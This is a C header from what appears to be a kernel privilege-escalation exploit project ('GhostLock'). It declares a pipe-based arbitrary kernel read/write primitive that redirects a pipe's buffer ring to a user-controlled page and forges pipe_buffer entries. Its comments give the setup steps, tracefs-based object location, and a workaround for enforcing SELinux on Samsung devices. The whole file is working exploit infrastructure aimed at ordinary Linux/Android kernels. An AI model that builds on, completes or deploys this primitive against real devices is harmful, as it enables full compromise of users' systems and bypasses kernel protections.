/* SPDX-License-Identifier: Apache-2.0 */
#ifndef GHOSTLOCK_SUPPORT_PIPE_RW_H
#define GHOSTLOCK_SUPPORT_PIPE_RW_H

/*
 * Own-pipe kernel R/W carrier (docs/analysis/pipe-rw-carrier-plan.md).
 *
 * One controlled 8-byte write points our pipe's `pipe_inode_info.bufs` at a
 * user-mapped marker page (4 KiB, mlocked, MADV_DONTFORK). With the ring state
 * head=2/tail=1 both read() and write() on the pipe's fds use `bufs[1]`; userspace
 * rewrites that pipe_buffer entry before every call, using `anon_pipe_buf_ops`
 * and the struct page of the target address. No /dev node is involved.
 *
 * Shared by the GhostLock KDP stage and the timer tool. C11 only.
 */

#include <stddef.h>
#include <stdint.h>

#include "support/trace_slide.h"

#ifdef __cplusplus
extern "C" {
#endif

#define PIPE_RW_MAX_CANDIDATES 8
/* The marker page offset holding the verification magic (also bufs[1]'s
 * first byte; Time-My-Galaxy's WR_MARK_OFF). */
#define PIPE_RW_MAGIC_OFF 0x28u
#define PIPE_RW_MAGIC 0x9e3779b97f4a7c15ULL
/* PIPE_BUF_FLAG_CAN_MERGE on every family here. */
#define PIPE_RW_FLAG_CAN_MERGE 0x10u

struct pipe_rw_facts {
    /* Image offset of anon_pipe_buf_ops from the runtime _text. */
    uint64_t anon_pipe_buf_ops;
    uint32_t info_size;
    uint32_t info_alloc;
    uint32_t bufs;
    uint32_t head;
    uint32_t tail;
    uint32_t buffer_size;
    uint32_t ring_bytes;
    uint32_t buffer_page;
    uint32_t buffer_offset;
    uint32_t buffer_len;
    uint32_t buffer_ops;
    uint32_t buffer_flags;
    uint32_t buffer_private;
    uint32_t struct_page_size;
    uint64_t page_offset_base;
    uint64_t vmemmap_start;
    /* Runtime image base (_text), the image's physical load including the
     * runtime physical slide, and the DRAM base (kernel_phys_offset). */
    uint64_t image_base;
    uint64_t image_phys_load;
    uint64_t phys_offset;
    /* Image VA window regarded as the kernel image. */
    uint64_t image_window;
};

/* True when every field is present and sane (mirrors has_pipe()). */
int pipe_rw_facts_complete(const struct pipe_rw_facts *facts);

struct pipe_rw {
    struct pipe_rw_facts facts;
    int pipefd[2];
    uint8_t *marker;
    size_t marker_len;
    uint64_t marker_va;
    uint64_t pipe_info;
    uint64_t orig_bufs;
    uint64_t ops_va;
    uint64_t cand_pfn[PIPE_RW_MAX_CANDIDATES];
    int cand_count;
    int event_kmalloc;
    int event_page_alloc;
    int ready;
    /* tracefs ownership: a caller that already runs its own tracefs scope
     * (the timer) sets trace_scope before pipe_rw_prepare_hinted; otherwise
     * trace_prepare begins own_scope and pipe_rw_trace_off ends it. */
    struct trace_slide_scope own_scope;
    struct trace_slide_scope *trace_scope;
    int trace_own_active;
    int trace_kmalloc_on;
    int trace_page_alloc_on;
};

/* Create the pipe + marker page and trace-locate the pipe objects and the
 * marker PFN candidates. 0 on success; -1 with err filled otherwise. No route
 * write is issued here. */
int pipe_rw_prepare(struct pipe_rw *p, const struct pipe_rw_facts *facts,
                    char *err, size_t errlen);

/* As pipe_rw_prepare, but accepts caller-discovered event-type ids for the
 * cases where the tracefs event `id` files are unreadable (a shell-domain
 * process under enforcing SELinux, e.g. the timer KDP mode on a Samsung
 * policy). A zero argument falls back to reading the id file. */
int pipe_rw_prepare_hinted(struct pipe_rw *p, const struct pipe_rw_facts *facts,
                           unsigned page_alloc_id, unsigned kmalloc_id,
                           char *err, size_t errlen);

/* The install write's target (pipe_info + bufs) and the marker page's
 * direct-map VA (the install value). */
uint64_t pipe_rw_install_target(const struct pipe_rw *p);
uint64_t pipe_rw_marker_va(const struct pipe_rw *p);
/* marker_va + PIPE_RW_MAGIC_OFF: the address a 32-bit read oracle can point
 * at to prove the marker page mapping (low 32 bits of PIPE_RW_MAGIC). */
uint64_t pipe_rw_marker_magic_va(const struct pipe_rw *p);
/* Point marker_va at candidate `index` (after a probe verified it). */
int pipe_rw_select_candidate(struct pipe_rw *p, int index);

/* Address arithmetic (pure; unit-tested). */
uint64_t pipe_rw_pfn_va(const struct pipe_rw_facts *f, uint64_t pfn);
uint64_t pipe_rw_direct_of_va(const struct pipe_rw_facts *f, uint64_t va);
uint64_t pipe_rw_page_of_va(const struct pipe_rw_facts *f, uint64_t va);
uint64_t pipe_rw_ops_va(const struct pipe_rw_facts *f);

/* Reset the marker page to zero (keep the pipe's ring state intact). Call
 * after the install write returns and before the first armed read/write. */
void pipe_rw_marker_reset(struct pipe_rw *p);

/* Populate a pipe_buffer at `entry` (in a page the caller owns, e.g. the
 * marker page or a timer payload page). `struct_page` is a struct page*. */
void pipe_rw_put_entry(const struct pipe_rw_facts *f, uint8_t *entry,
                       uint64_t ops_va, uint64_t struct_page, uint32_t offset,
                       uint32_t len, uint32_t flags);

/* Arm bufs[1] of the marker page for a target kernel VA. */
int pipe_rw_arm_read(struct pipe_rw *p, uint64_t target_va, uint32_t len);
int pipe_rw_arm_write(struct pipe_rw *p, uint64_t target_va, uint32_t len);

/* Armed I/O. Writes merge into the armed entry and verify the entry's len
 * moved; reads always leave the buffer non-empty (never pipe_buf_release). */
int pipe_rw_read(struct pipe_rw *p, uint64_t target, void *out, size_t len);
int pipe_rw_write(struct pipe_rw *p, uint64_t target, const void *in,
                  size_t len);
int pipe_rw_read64(struct pipe_rw *p, uint64_t target, uint64_t *out);
int pipe_rw_write64(struct pipe_rw *p, uint64_t target, uint64_t value);
int pipe_rw_read32(struct pipe_rw *p, uint64_t target, uint32_t *out);
int pipe_rw_write32(struct pipe_rw *p, uint64_t target, uint32_t value);

/* Post-install check: read64(pipe_info + bufs) == marker_va. */
int pipe_rw_probe(const struct pipe_rw *p);

/* Write orig_bufs back into pipe_info.bufs through the pipe. After this the
 * pipe is an ordinary pipe again. */
int pipe_rw_restore(struct pipe_rw *p);

/* Best-effort: release the trace events this module enabled (the last owner
 * removes the trigger with "!enable_event:kmem:<event>"). When the module owns
 * its scope (no caller-provided trace_scope), it also restores the ring size,
 * tracing_on and clears the trace ring. */
void pipe_rw_trace_off(struct pipe_rw *p);

#ifdef __cplusplus
}
#endif

#endif /* GHOSTLOCK_SUPPORT_PIPE_RW_H */
